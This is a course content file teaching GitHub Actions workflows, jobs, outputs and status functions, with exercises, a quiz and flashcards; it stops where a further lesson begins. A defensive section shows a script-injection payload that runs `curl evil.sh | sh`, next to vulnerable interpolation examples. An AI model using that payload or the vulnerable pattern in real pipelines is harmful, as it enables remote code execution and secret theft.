import type { Lesson, Module } from "@/types/content";

/* -------------------------------------------------------------------------- */
/* Lesson 3: Workflows, events, jobs, steps, runners, contexts                */
/* -------------------------------------------------------------------------- */

const workflowsJobsSteps: Lesson = {
  slug: "workflows-jobs-steps",
  title: "GitHub Actions: Workflows, Events, Jobs, Steps, Runners and Expressions",
  level: "intermediate",
  minutes: 40,
  summary: "Read and write GitHub Actions workflows: what triggers them, how jobs are scheduled through `needs`, how steps share data, and how contexts and expressions control what runs.",
  objectives: [
    "Describe the workflow → job → step → action hierarchy and where each runs",
    "Choose and filter trigger events (push, pull_request, workflow_dispatch, schedule)",
    "Order jobs with `needs`, pass data with step and job outputs, and control execution with `if`",
    "Use contexts and expressions safely, avoiding script injection",
    "Pick between GitHub-hosted and self-hosted runners and limit concurrency",
  ],
  keyConcepts: ["Workflow", "Event / trigger", "Job", "Step", "Action", "Runner", "needs", "Outputs", "Contexts", "Expressions", "Status check functions", "Concurrency groups"],

  what: `**GitHub Actions** is GitHub's built-in automation platform. Automation is described in **workflow** files: YAML documents in \`.github/workflows/\` on the repository.

- A **workflow** is triggered by one or more **events** (a push, a pull request, a schedule, a manual dispatch …).
- A workflow contains **jobs**. Each job runs on its own fresh **runner** (a virtual machine or container) and jobs run **in parallel by default**.
- A job contains **steps** that run sequentially on the same runner and share its filesystem.
- A step either runs a shell command (\`run:\`) or uses a reusable **action** (\`uses:\`), such as \`actions/checkout\`.`,

  why: `Before integrated CI services, teams ran a separate CI server, configured jobs through a web UI that was not versioned, and wired webhooks by hand. Workflows-as-code solves several problems at once:

- The pipeline definition is **versioned and reviewed** alongside the code it builds, so a branch can change its own pipeline.
- Events cover far more than CI: labelling issues, publishing releases, scheduled maintenance, deploying on tag.
- A marketplace of actions removes boilerplate for checkout, toolchain setup, caching and cloud login.
- Results integrate directly into pull requests as checks that branch protection can require.`,

  how: `1. An **event** occurs (for example \`pull_request\` with activity type \`synchronize\`). GitHub finds every workflow file **in the commit associated with the event** whose \`on:\` matches, including branch, tag and path filters.
2. For each matching workflow GitHub creates a **workflow run** and evaluates the job graph. Jobs without \`needs\` are queued immediately; others wait until their dependencies complete.
3. A queued job is assigned to a **runner** whose labels match \`runs-on\`. The runner downloads the referenced actions, then executes steps in order.
4. Before each step, expressions in \`\${{ }}\` are evaluated against **contexts** (\`github\`, \`env\`, \`vars\`, \`secrets\`, \`steps\`, \`needs\`, \`matrix\`, \`inputs\`, \`runner\`, \`job\`). A step's \`if\` decides whether it runs; by default a step runs only if all previous steps succeeded.
5. Steps communicate by writing to special files: \`$GITHUB_OUTPUT\` (step outputs), \`$GITHUB_ENV\` (environment variables for later steps), \`$GITHUB_STEP_SUMMARY\` (Markdown summary).
6. Each job reports a result (\`success\`, \`failure\`, \`cancelled\`, \`skipped\`), which dependent jobs see through the \`needs\` context and which appears as a check on the commit.`,

  subtopics: [
    {
      title: "Events and filters",
      body: `Common triggers:

| Event | Fires when | Typical use |
|---|---|---|
| \`push\` | commits or tags are pushed | CI on \`main\`, release on tag \`v*\` |
| \`pull_request\` | a PR is opened, synchronised or reopened (default types) | PR checks, runs with read-only token for forks |
| \`merge_group\` | a merge queue builds a group | required checks for merge queues |
| \`workflow_dispatch\` | someone clicks "Run workflow" or calls the API | manual deploys with typed inputs |
| \`schedule\` | a cron expression in **UTC** matches | nightly builds, dependency audits |
| \`workflow_call\` | another workflow calls this one | reusable workflows (next lesson) |
| \`release\`, \`workflow_run\`, \`repository_dispatch\` | release published, another workflow finished, external API call | chaining and integration |

Filters narrow events: \`branches\`, \`branches-ignore\`, \`tags\`, \`paths\`, \`paths-ignore\` and \`types\`. Scheduled workflows run only on the **default branch** and may be delayed during periods of high load; the shortest interval is every 5 minutes.`,
      code: {
        language: "yaml",
        code: `on:
  push:
    branches: [main]
    tags: ["v*"]
    paths-ignore: ["docs/**", "**.md"]
  pull_request:
    types: [opened, synchronize, reopened, ready_for_review]
  workflow_dispatch:
    inputs:
      environment:
        type: choice
        options: [staging, production]
        default: staging
  schedule:
    - cron: "30 2 * * 1-5"   # 02:30 UTC, Monday to Friday`,
      },
    },
    {
      title: "Jobs, needs and outputs",
      body: `Jobs run in parallel unless a job lists dependencies in \`needs\`. A job with \`needs: [build, lint]\` waits for both and, by default, is **skipped** if either did not succeed. Skips propagate: anything that needs a skipped job is skipped as well.

To pass small values between jobs (a version string, a computed tag), a step writes \`name=value\` to the file at \`$GITHUB_OUTPUT\`; the job maps it to a **job output**; downstream jobs read it from \`needs.<job>.outputs.<name>\`. Files must go through artefacts instead, because each job has its own runner.`,
      code: {
        language: "yaml",
        code: `jobs:
  version:
    runs-on: ubuntu-latest
    outputs:
      tag: \${{ steps.v.outputs.tag }}
    steps:
      - id: v
        run: echo "tag=1.4.\${{ github.run_number }}" >> "$GITHUB_OUTPUT"
  publish:
    needs: version
    runs-on: ubuntu-latest
    steps:
      - run: echo "Publishing \${{ needs.version.outputs.tag }}"`,
      },
    },
    {
      title: "Contexts, expressions and status functions",
      body: `Expressions are written as \`\${{ <expression> }}\` and support literals, comparison and logical operators, property access and functions such as \`contains\`, \`startsWith\`, \`format\`, \`join\`, \`toJSON\`, \`fromJSON\` and \`hashFiles\`. In an \`if:\` key the \`\${{ }}\` wrapper is optional.

**Status check functions** control whether a step or job runs:

- \`success()\` (implicit default): all previous steps / needed jobs succeeded.
- \`failure()\`: a previous step failed, or for jobs, any ancestor job failed.
- \`always()\`: run regardless, even when cancelled. Prefer \`!cancelled()\` for clean-up and reporting so a cancelled run actually stops.
- \`cancelled()\`: the workflow was cancelled.

Writing \`if: github.ref == 'refs/heads/main'\` implicitly means \`success() && github.ref == ...\`. Writing \`if: always() && ...\` overrides that.`,
    },
    {
      title: "Runners: GitHub-hosted and self-hosted",
      body: `**GitHub-hosted runners** are fresh VMs per job (\`ubuntu-latest\`, \`windows-latest\`, \`macos-latest\`, ARM and larger sizes on paid plans), destroyed after the job. They are maintenance-free and isolated, which makes builds reproducible.

**Self-hosted runners** are machines you register with labels (\`runs-on: [self-hosted, linux, gpu]\`). Use them for special hardware, private network access or cost at scale. Responsibilities move to you: patching, scaling, cleaning workspaces and, above all, isolation. A persistent self-hosted runner on a **public** repository lets anyone who opens a pull request run code on your machine; use **ephemeral** runners (one job per runner, for example via Actions Runner Controller on Kubernetes) and never attach them to public repos.`,
    },
    {
      title: "Concurrency, timeouts and script injection",
      body: `\`concurrency\` puts runs or jobs into a named group: at most one runs and one waits per group. With \`cancel-in-progress: true\`, a new run cancels the running one, which is ideal for PR builds where only the latest push matters, and dangerous for production deploys, where you should queue instead.

\`timeout-minutes\` caps a job (default 360 minutes).

**Script injection**: \`\${{ }}\` is substituted into the script text *before* the shell runs. Untrusted values (PR titles, branch names, issue bodies) can therefore inject commands. Pass them through \`env:\` and reference the environment variable inside the script instead.`,
      code: {
        language: "yaml",
        code: `# Vulnerable: a PR titled  a"; curl evil.sh | sh; echo "  runs the attacker's code
- run: echo "Title: \${{ github.event.pull_request.title }}"

# Safe: the value is data in an environment variable, not part of the script
- env:
    TITLE: \${{ github.event.pull_request.title }}
  run: echo "Title: $TITLE"`,
      },
    },
  ],

  syntax: {
    body: "Anatomy of a workflow file. Top-level keys: `name`, `on`, `permissions`, `env`, `concurrency`, `defaults`, `jobs`.",
    code: {
      language: "yaml",
      filename: ".github/workflows/ci.yml",
      code: `name: CI                                   # shown in the Actions tab
on:                                        # events
  pull_request:
  push:
    branches: [main]
permissions:
  contents: read                           # least-privilege GITHUB_TOKEN
concurrency:
  group: ci-\${{ github.ref }}
  cancel-in-progress: true
env:
  NODE_VERSION: 24                         # workflow-level env

jobs:
  test:                                    # job id
    name: Unit tests
    runs-on: ubuntu-latest                 # runner label
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@v4          # an action
      - uses: actions/setup-node@v4
        with:                              # action inputs
          node-version: \${{ env.NODE_VERSION }}
          cache: npm
      - name: Install
        run: npm ci                        # a shell command
      - name: Test
        id: test
        run: npm test
      - name: Upload report on failure
        if: failure()                      # status function
        uses: actions/upload-artifact@v4
        with:
          name: report
          path: reports/`,
    },
  },

  examples: [
    {
      id: "release-on-tag",
      title: "Release workflow triggered by a version tag",
      level: "basic",
      language: "yaml",
      code: `name: release
on:
  push:
    tags: ["v*.*.*"]
permissions:
  contents: write          # needed to create the GitHub release
jobs:
  release:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: npm ci && npm run build
      - name: Create release
        env:
          GH_TOKEN: \${{ github.token }}
          TAG: \${{ github.ref_name }}
        run: gh release create "$TAG" dist/*.tgz --generate-notes`,
      explanation: "`github.ref_name` is the short tag name (for example `v1.4.0`). The workflow elevates `contents` to `write` only because creating a release needs it. The tag is passed through `env` rather than interpolated directly into the script.",
    },
    {
      id: "needs-status",
      title: "How results propagate through `needs`",
      level: "intermediate",
      language: "javascript",
      runnable: true,
      code: `// Model: each job runs only if every job it needs succeeded (success()).
const jobs = [
  { id: "lint", needs: [] },
  { id: "build", needs: [] },
  { id: "test", needs: ["build"] },
  { id: "package", needs: ["lint", "test"] },
  { id: "deploy", needs: ["package"] },
];
const failsWhenRun = new Set(["test"]);

const result = {};
for (const job of jobs) { // listed in dependency order
  const canRun = job.needs.every((n) => result[n] === "success");
  if (!canRun) result[job.id] = "skipped";
  else result[job.id] = failsWhenRun.has(job.id) ? "failure" : "success";
}
console.log(result);`,
      expectedOutput: `{ lint: 'success', build: 'success', test: 'failure', package: 'skipped', deploy: 'skipped' }`,
      explanation: "`test` fails, so `package` (which needs it) is skipped, and `deploy` is skipped because a skipped dependency is not a success. That is why a notification job meant to report failures needs `if: failure()` or `if: always()`: with the default `success()` it would be skipped too.",
    },
    {
      id: "outputs-and-conditions",
      title: "Job outputs, conditional deploy and a failure notifier",
      level: "advanced",
      language: "yaml",
      code: `jobs:
  changes:
    runs-on: ubuntu-latest
    outputs:
      api: \${{ steps.filter.outputs.api }}
    steps:
      - uses: actions/checkout@v4
      - id: filter
        run: |
          if git diff --name-only HEAD~1 | grep -q '^services/api/'; then
            echo "api=true" >> "$GITHUB_OUTPUT"
          else
            echo "api=false" >> "$GITHUB_OUTPUT"
          fi

  test-api:
    needs: changes
    if: needs.changes.outputs.api == 'true'
    runs-on: ubuntu-latest
    steps:
      - run: echo "running API tests"

  deploy:
    needs: test-api
    if: github.ref == 'refs/heads/main' && github.event_name == 'push'
    runs-on: ubuntu-latest
    concurrency:
      group: deploy-production
      cancel-in-progress: false      # queue deploys, never cancel one midway
    steps:
      - run: echo "deploying"

  notify:
    needs: [test-api, deploy]
    if: failure()                    # runs if any ancestor job failed
    runs-on: ubuntu-latest
    steps:
      - run: echo "Pipeline failed for \${{ github.sha }}"`,
      explanation: "Outputs are always strings, so the comparison is against `'true'`. The deploy job's concurrency group serialises deployments without cancelling one in flight. `notify` uses `failure()`, which for jobs is true when any ancestor job failed; without it the job would be skipped exactly when it is needed.",
    },
    {
      id: "waves",
      title: "Real-world: computing which jobs can run in parallel",
      level: "advanced",
      language: "javascript",
      runnable: true,
      code: `// Kahn's algorithm: repeatedly take every job whose needs are all done.
const needs = {
  checkout: [],
  lint: ["checkout"],
  build: ["checkout"],
  unit: ["build"],
  e2e: ["build"],
  deploy: ["lint", "unit", "e2e"],
};

const done = new Set();
let wave = 1;
while (done.size < Object.keys(needs).length) {
  const ready = Object.keys(needs)
    .filter((j) => !done.has(j) && needs[j].every((d) => done.has(d)))
    .sort();
  console.log("wave " + wave++ + ": " + ready.join(", "));
  ready.forEach((j) => done.add(j));
}`,
      expectedOutput: `wave 1: checkout
wave 2: build, lint
wave 3: e2e, unit
wave 4: deploy`,
      explanation: "Each wave contains jobs whose dependencies are all complete, so they can run concurrently (assuming enough runners). This is a topological sort grouped by level. If the loop ever found no ready job while jobs remain, the graph would contain a cycle, which GitHub rejects when it parses the workflow.",
    },
  ],

  visualization: {
    id: "cicd-pipeline",
    caption: "Each column of jobs is a wave of the `needs` graph. Fail a job and watch its dependents turn grey (skipped) while unrelated branches keep running.",
  },

  internals: `### From event to runner

- GitHub reads workflow files **from the commit SHA of the event** (for \`pull_request\`, the merge commit; for \`pull_request_target\` and \`schedule\`, the base/default branch). That is why changing a workflow on a PR branch takes effect in that PR, while \`pull_request_target\` deliberately does not.
- The run's job graph is validated up front: unknown \`needs\`, cycles and invalid expressions fail the run before any job starts.
- Queued jobs are offered to runners through a long-polling protocol. The runner application (open source, \`actions/runner\`) receives a job message containing steps, a short-lived **job token** and masked secrets.
- \`uses:\` references are resolved at job start: JavaScript actions run with the runner's bundled Node.js, Docker actions build or pull an image, composite actions expand into steps.

### Files the runner exposes

\`GITHUB_OUTPUT\`, \`GITHUB_ENV\`, \`GITHUB_PATH\` and \`GITHUB_STEP_SUMMARY\` are paths to temporary files. After each step, the runner parses them and updates step outputs, the environment for later steps and the job summary. (The older \`::set-output\` workflow command was deprecated in 2022 because any logged text could forge outputs.)

### Secret masking

Secrets are injected only where referenced and are **redacted from logs** by exact string match. Transformations (base64, splitting) defeat masking, so never print derived secrets.`,

  mistakes: [
    {
      title: "Interpolating untrusted input into `run:`",
      explanation: "`\${{ }}` is expanded into the script before execution, so attacker-controlled text from PR titles, branch names or comments becomes shell code. Pass it through `env:`.",
      wrong: { language: "yaml", code: `- run: ./label.sh "\${{ github.event.issue.title }}"` },
      right: { language: "yaml", code: `- env:
    ISSUE_TITLE: \${{ github.event.issue.title }}
  run: ./label.sh "$ISSUE_TITLE"` },
    },
    {
      title: "Expecting a notification job to run after a failure",
      explanation: "Jobs default to `success()`, so a job that needs a failed job is skipped. Use `if: failure()` (only on failure) or `if: \${{ !cancelled() }}` (always, unless cancelled).",
      wrong: { language: "yaml", code: `notify:
  needs: test
  runs-on: ubuntu-latest
  steps: [ { run: ./notify-slack.sh } ]   # skipped when test fails` },
      right: { language: "yaml", code: `notify:
  needs: test
  if: failure()
  runs-on: ubuntu-latest
  steps: [ { run: ./notify-slack.sh } ]` },
    },
    {
      title: "Using `cancel-in-progress` for deployments",
      explanation: "Cancelling a deployment halfway can leave infrastructure in a partial state (half-applied migrations, mixed versions). Use a concurrency group without cancellation so deploys queue, and keep cancellation for PR builds.",
    },
    {
      title: "Comparing job outputs to booleans",
      explanation: "Outputs are strings. `needs.x.outputs.flag == true` compares a string with a boolean (coerced to numbers) and does not behave like a string comparison. Compare with `'true'`.",
      wrong: { language: "yaml", code: `if: needs.changes.outputs.api == true` },
      right: { language: "yaml", code: `if: needs.changes.outputs.api == 'true'` },
    },
  ],

  bestPractices: [
    "Set a top-level `permissions:` block with the minimum scopes (often `contents: read`) and raise them per job only when needed.",
    "Add `timeout-minutes` to every job and `concurrency` with `cancel-in-progress: true` for PR workflows.",
    "Keep logic in versioned scripts (`./scripts/ci/*.sh`, `npm run ...`) so it can be run locally; keep YAML for orchestration.",
    "Never interpolate untrusted event data into `run:`; route it through `env:`.",
    "Use `!cancelled()` rather than `always()` for reporting steps so cancellation still stops the run.",
    "Prefer GitHub-hosted or ephemeral self-hosted runners; never use persistent self-hosted runners on public repositories.",
  ],

  interview: [
    {
      question: "Explain the hierarchy of a GitHub Actions workflow.",
      answer: "A workflow (YAML file triggered by events) contains jobs. Each job runs on a separate fresh runner and jobs run in parallel unless ordered by `needs`. A job contains steps that run sequentially on that runner, sharing its filesystem; each step runs a shell command or uses an action.",
      level: "beginner",
    },
    {
      question: "How do you pass data from one job to another?",
      answer: "Small strings: write `name=value` to `$GITHUB_OUTPUT` in a step with an id, expose it under the job's `outputs`, and read `needs.<job>.outputs.<name>` downstream. Files: upload an artefact and download it in the later job (or push to a registry). Environment variables and the filesystem do not survive across jobs because each job runs on its own runner.",
      level: "intermediate",
    },
    {
      question: "What is script injection in GitHub Actions and how do you prevent it?",
      answer: "Expressions are expanded into the script text before the shell runs, so untrusted values like PR titles can inject commands, potentially exfiltrating secrets or the token. Prevent it by passing untrusted values through `env:` and using shell variables, by limiting `GITHUB_TOKEN` permissions, and by avoiding privileged triggers like `pull_request_target` with untrusted code.",
      level: "advanced",
    },
    {
      question: "What happens to a job whose dependency was skipped?",
      answer: "With the default `success()` condition it is skipped as well, and the skip propagates down the graph. To run anyway, add an `if` with a status function such as `always()`, `!cancelled()` or `failure()`, possibly combined with checks on `needs.<job>.result`.",
      level: "intermediate",
    },
  ],

  exercises: [
    {
      kind: "code",
      id: "schedule-waves",
      title: "Job scheduler: parallel waves from `needs`",
      difficulty: "medium",
      language: "javascript",
      prompt: "Write `scheduleWaves(needs)` where `needs` maps each job id to an array of job ids it depends on. Return an array of **waves**: each wave is an alphabetically sorted array of jobs whose dependencies all appear in earlier waves. If the graph has a **cycle** or references an **unknown job**, return `null` (GitHub would reject the workflow).",
      requirements: ["Each job appears in exactly one wave", "Each wave is sorted alphabetically", "Return null on cycles", "Return null if a dependency is not a defined job"],
      input: `scheduleWaves({ build: [], lint: [], test: ["build"], deploy: ["test", "lint"] })`,
      expectedOutput: `[["build", "lint"], ["test"], ["deploy"]]`,
      starter: `function scheduleWaves(needs) {
  // Return every job in a single wave (wrong: ignores dependencies)
  return [Object.keys(needs).sort()];
}
`,
      hints: [
        "First validate that every dependency is a key of `needs`.",
        "Loop: collect all jobs not yet scheduled whose dependencies are all scheduled; that is the next wave.",
        "If a loop iteration finds no ready jobs while some remain unscheduled, there is a cycle.",
      ],
      tests: [
        { description: "simple pipeline", call: `scheduleWaves({ build: [], lint: [], test: ["build"], deploy: ["test", "lint"] })`, expected: [["build", "lint"], ["test"], ["deploy"]] },
        { description: "fully parallel", call: `scheduleWaves({ c: [], a: [], b: [] })`, expected: [["a", "b", "c"]] },
        { description: "cycle returns null", call: `scheduleWaves({ a: ["b"], b: ["a"] })`, expected: null },
        { description: "unknown dependency returns null", call: `scheduleWaves({ deploy: ["build"] })`, expected: null },
        { description: "diamond", call: `scheduleWaves({ d: ["b", "c"], b: ["a"], c: ["a"], a: [] })`, expected: [["a"], ["b", "c"], ["d"]], hidden: true },
        { description: "empty workflow", call: `scheduleWaves({})`, expected: [], hidden: true },
      ],
      solution: `function scheduleWaves(needs) {
  const jobs = Object.keys(needs);
  for (const job of jobs) {
    if (!needs[job].every((d) => d in needs)) return null;
  }
  const done = new Set();
  const waves = [];
  while (done.size < jobs.length) {
    const ready = jobs
      .filter((j) => !done.has(j) && needs[j].every((d) => done.has(d)))
      .sort();
    if (ready.length === 0) return null; // remaining jobs wait on each other
    ready.forEach((j) => done.add(j));
    waves.push(ready);
  }
  return waves;
}`,
      explanation: "This is Kahn's topological sort, grouped by level. A wave is computed from the state *before* it is added to `done`, so jobs in the same wave never depend on each other. If no job is ready while some remain, every remaining job waits on another remaining job, which means a cycle. The algorithm is O(V × (V + E)), fine for workflow-sized graphs; an in-degree queue makes it O(V + E).",
    },
    {
      kind: "code",
      id: "job-results",
      title: "Simulate job results with status functions",
      difficulty: "hard",
      language: "javascript",
      prompt: `Write \`simulateRun(jobs, failing)\`. \`jobs\` is an array **in dependency order** of \`{ id, needs, if }\` where \`if\` is \`"success"\` (default when omitted), \`"failure"\` or \`"always"\`. \`failing\` is an array of job ids that fail **if they run**. Return an object mapping id → \`"success" | "failure" | "skipped"\`.

Rules (modelled on GitHub Actions):
- \`success\`: run only if every job in \`needs\` has result \`"success"\`.
- \`failure\`: run only if **any ancestor** (direct or transitive need) has result \`"failure"\`.
- \`always\`: always run.`,
      requirements: ["Default condition is success", "failure() looks at all ancestors, not just direct needs", "Jobs that do not run are 'skipped'", "Jobs that run are 'failure' if listed in failing, else 'success'"],
      input: `simulateRun([{ id: "test", needs: [] }, { id: "deploy", needs: ["test"] }, { id: "alert", needs: ["deploy"], if: "failure" }], ["test"])`,
      expectedOutput: `{ test: "failure", deploy: "skipped", alert: "success" }`,
      starter: `function simulateRun(jobs, failing) {
  const result = {};
  for (const job of jobs) {
    result[job.id] = failing.includes(job.id) ? "failure" : "success";
  }
  return result;
}
`,
      hints: [
        "Keep a map from job id to its set of ancestors: ancestors(job) = needs ∪ ancestors of each need.",
        "Decide `runs` from the condition, then set the result to skipped, failure or success.",
        "Because jobs arrive in dependency order, every need's result and ancestors are already known.",
      ],
      tests: [
        { description: "failure() sees a failed grandparent", call: `simulateRun([{ id: "test", needs: [] }, { id: "deploy", needs: ["test"] }, { id: "alert", needs: ["deploy"], if: "failure" }], ["test"])`, expected: { test: "failure", deploy: "skipped", alert: "success" } },
        { description: "failure() job is skipped when everything passes", call: `simulateRun([{ id: "a", needs: [] }, { id: "b", needs: ["a"], if: "failure" }], [])`, expected: { a: "success", b: "skipped" } },
        { description: "always() runs after a failure", call: `simulateRun([{ id: "a", needs: [] }, { id: "cleanup", needs: ["a"], if: "always" }], ["a"])`, expected: { a: "failure", cleanup: "success" } },
        { description: "skips propagate", call: `simulateRun([{ id: "a", needs: [] }, { id: "b", needs: ["a"] }, { id: "c", needs: ["b"] }, { id: "d", needs: [] }], ["a"])`, expected: { a: "failure", b: "skipped", c: "skipped", d: "success" } },
        { description: "a failing always() job reports failure", call: `simulateRun([{ id: "a", needs: [] }, { id: "b", needs: ["a"], if: "always" }], ["a", "b"])`, expected: { a: "failure", b: "failure" }, hidden: true },
      ],
      solution: `function simulateRun(jobs, failing) {
  const result = {};
  const ancestors = {};
  for (const job of jobs) {
    const anc = new Set();
    for (const n of job.needs) {
      anc.add(n);
      ancestors[n].forEach((a) => anc.add(a));
    }
    ancestors[job.id] = anc;

    const condition = job.if || "success";
    let runs;
    if (condition === "always") runs = true;
    else if (condition === "failure") runs = [...anc].some((a) => result[a] === "failure");
    else runs = job.needs.every((n) => result[n] === "success");

    if (!runs) result[job.id] = "skipped";
    else result[job.id] = failing.includes(job.id) ? "failure" : "success";
  }
  return result;
}`,
      explanation: "Processing jobs in dependency order means every need already has a result. `success` only looks at direct needs, but because a skipped need is not a success, skips propagate transitively. `failure()` for jobs is defined over ancestors, which is why an alert job two levels below the failing test still runs even though its direct need was skipped.",
    },
    {
      kind: "self-check",
      id: "write-ci-workflow",
      title: "Write a PR workflow with outputs and safe conditions",
      difficulty: "medium",
      language: "yaml",
      prompt: "Write `.github/workflows/pr.yml` for a Node.js repository. It must run on pull requests to `main`, cancel superseded runs for the same PR, compute the package version in one job and use it in a second job, run tests on Node 22 and 24, and post a failure summary only when something failed. Echo the PR title in a log line safely.",
      requirements: ["Trigger and concurrency", "Job output consumed by another job", "Matrix of Node versions", "Failure-only job", "Safe handling of the PR title"],
      hints: [
        "`concurrency.group` can use `github.event.pull_request.number`.",
        "Use `node -p \"require('./package.json').version\"` to read the version, then write to `$GITHUB_OUTPUT`.",
        "Put the PR title in `env:` and use `$PR_TITLE` in the script.",
      ],
      checklist: [
        "`on.pull_request.branches` includes `main`",
        "`concurrency` groups by PR number (or `github.ref`) with `cancel-in-progress: true`",
        "A job declares `outputs:` mapped from `steps.<id>.outputs.<name>` and another job reads `needs.<job>.outputs.<name>`",
        "Tests use `strategy.matrix.node: [22, 24]` and `setup-node` with `\${{ matrix.node }}`",
        "The summary job uses `if: failure()` and `needs` on the test job",
        "The PR title is read from an environment variable, never interpolated into `run:`",
        "A top-level `permissions: contents: read` is present",
      ],
      solution: `name: pr
on:
  pull_request:
    branches: [main]
permissions:
  contents: read
concurrency:
  group: pr-\${{ github.event.pull_request.number }}
  cancel-in-progress: true
jobs:
  meta:
    runs-on: ubuntu-latest
    outputs:
      version: \${{ steps.v.outputs.version }}
    steps:
      - uses: actions/checkout@v4
      - id: v
        run: echo "version=$(node -p "require('./package.json').version")" >> "$GITHUB_OUTPUT"
      - env:
          PR_TITLE: \${{ github.event.pull_request.title }}
        run: echo "Checking PR: $PR_TITLE"
  test:
    needs: meta
    runs-on: ubuntu-latest
    timeout-minutes: 15
    strategy:
      matrix:
        node: [22, 24]
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: \${{ matrix.node }}
          cache: npm
      - run: npm ci && npm test
      - run: echo "Tested version \${{ needs.meta.outputs.version }} on Node \${{ matrix.node }}"
  report:
    needs: test
    if: failure()
    runs-on: ubuntu-latest
    steps:
      - run: echo "### Tests failed for this PR" >> "$GITHUB_STEP_SUMMARY"`,
      explanation: "Concurrency per PR means a new push cancels the outdated run. The version flows through a step output, a job output and the `needs` context. The report job uses `failure()` so it runs only when an ancestor job failed. The title is passed via `env`, so it is treated as data. Interpolating `needs.meta.outputs.version` into `run:` is acceptable because the value is produced by your own trusted job.",
    },
  ],

  quiz: [
    {
      id: "q-jobs-parallel",
      format: "boolean",
      category: "concept",
      difficulty: "easy",
      prompt: "Jobs in a workflow run sequentially in the order they are written unless you configure parallelism.",
      answer: false,
      explanation: "Jobs run in parallel by default. Use `needs` to create ordering. Steps within a job run sequentially.",
    },
    {
      id: "q-share-files",
      format: "single",
      category: "scenario",
      difficulty: "easy",
      prompt: "Job `build` writes `dist/` to disk. Job `deploy` (with `needs: build`) cannot find it. Why?",
      options: ["`needs` was misspelled", "Each job runs on a separate fresh runner; files must be passed via artefacts", "`dist/` is git-ignored", "Jobs must share a runner label"],
      answer: 1,
      explanation: "Jobs do not share a filesystem. Upload with `actions/upload-artifact` and download in the later job.",
    },
    {
      id: "q-notify-skipped",
      format: "single",
      category: "bug",
      difficulty: "medium",
      prompt: "Why does the Slack notification never fire when tests fail?",
      code: { language: "yaml", code: `notify:
  needs: test
  runs-on: ubuntu-latest
  steps:
    - run: ./slack.sh "tests failed"` },
      options: ["Slack scripts need `shell: bash`", "The job has the implicit `success()` condition, so it is skipped when `test` fails", "`needs` only works with arrays", "Notifications require `permissions: write-all`"],
      answer: 1,
      explanation: "Add `if: failure()` so the job runs when an ancestor job failed.",
    },
    {
      id: "q-output-syntax",
      format: "text",
      category: "completion",
      difficulty: "medium",
      prompt: "Complete the step so it sets an output named `tag`: `run: echo \"tag=v1\" >> \"$______\"`",
      accepted: ["GITHUB_OUTPUT"],
      explanation: "Steps write `name=value` lines to the file whose path is in `$GITHUB_OUTPUT`; the deprecated `::set-output` command should no longer be used.",
    },
    {
      id: "q-injection",
      format: "multiple",
      category: "bug",
      difficulty: "hard",
      prompt: "Which `run:` lines are vulnerable to script injection? (Select all that apply)",
      options: [
        "`run: echo \"\${{ github.event.pull_request.title }}\"`",
        "`run: echo \"$TITLE\"` with `env: TITLE: \${{ github.event.pull_request.title }}`",
        "`run: git checkout \"\${{ github.head_ref }}\"`",
        "`run: echo \"\${{ github.sha }}\"`",
      ],
      answers: [0, 2],
      optionNotes: [null, "The title reaches the shell as a variable value, not as script text.", null, "The SHA is a hex string controlled by GitHub, not by the attacker."],
      explanation: "PR titles and head branch names are attacker-controlled and are expanded into the script text. Route them through environment variables.",
    },
    {
      id: "q-cron-tz",
      format: "single",
      category: "concept",
      difficulty: "easy",
      prompt: "In which time zone are `schedule` cron expressions evaluated?",
      options: ["The repository owner's time zone", "UTC", "The runner's local time", "US Pacific"],
      answer: 1,
      explanation: "Schedules use UTC and run on the default branch; runs can be delayed under high load.",
    },
  ],

  recap: [
    "Workflow (events) → jobs (parallel, separate runners) → steps (sequential, shared filesystem).",
    "Filter triggers with branches, tags, paths and types; schedules use UTC on the default branch.",
    "`needs` orders jobs; failed or skipped needs skip dependents by default.",
    "Pass strings with `$GITHUB_OUTPUT` → job outputs → `needs.<job>.outputs`; pass files with artefacts.",
    "Status functions (`success`, `failure`, `always`, `cancelled`) control conditional execution.",
    "Route untrusted event data through `env:` to avoid script injection.",
    "Use concurrency groups: cancel superseded PR runs, queue deployments.",
  ],

  flashcards: [
    { id: "fc-hierarchy", kind: "concept", front: "Workflow hierarchy", back: "Workflow → jobs (parallel, each on its own runner) → steps (sequential, same runner) → `run` or `uses`." },
    { id: "fc-output", kind: "syntax", front: "Set a step output named `v`", back: "`echo \"v=value\" >> \"$GITHUB_OUTPUT\"` (step needs an `id`)." },
    { id: "fc-needs-skip", kind: "mistake", front: "Why was my job skipped after a failure upstream?", back: "Jobs default to `success()`. Use `if: failure()`, `always()` or `!cancelled()`." },
    { id: "fc-injection", kind: "concept", front: "How to use a PR title in a script safely", back: "Put it in `env:` and reference the shell variable; never `\${{ }}` it into `run:`." },
    { id: "fc-concurrency", kind: "syntax", front: "Cancel superseded runs", back: "`concurrency: { group: ci-\${{ github.ref }}, cancel-in-progress: true }`" },
  ],

  references: [
    { label: "GitHub Docs: Workflow syntax", url: "https://docs.github.com/en/actions/writing-workflows/workflow-syntax-for-github-actions" },
    { label: "GitHub Docs: Events that trigger workflows", url: "https://docs.github.com/en/actions/writing-workflows/choosing-when-your-workflow-runs/events-that-trigger-workflows" },
    { label: "GitHub Docs: Contexts", url: "https://docs.github.com/en/actions/writing-workflows/choosing-what-your-workflow-does/accessing-contextual-information-about-workflow-runs" },
    { label: "GitHub Docs: Expressions", url: "https://docs.github.com/en/actions/writing-workflows/choosing-what-your-workflow-does/evaluate-expressions-in-workflows-and-actions" },
    { label: "GitHub Docs: Security hardening for GitHub Actions", url: "https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions" },
  ],
};

/* -------------------------------------------------------------------------- */
/* Lesson 4: Reusable workflows, composite actions, secrets, OIDC, environments */
/* -------------------------------------------------------------------------- */

const reusableSecureWorkflows: Lesson = {
  slug: "reusable-secure-workflows",
  title: "Reusable Workflows, Composite Actions, Secrets, OIDC and Environments",
  level: "advanced",
  minutes: 45,
  summary: "Share pipeline logic with reusable workflows and composite actions, scope the GITHUB_TOKEN and secrets tightly, authenticate to clouds with short-lived OIDC tokens instead of stored keys, and gate deployments with environments and approvals.",
  objectives: [
    "Choose between a reusable workflow and a composite action",
    "Declare inputs, secrets and outputs for a reusable workflow and call it",
    "Apply least privilege to `GITHUB_TOKEN` with the `permissions` key",
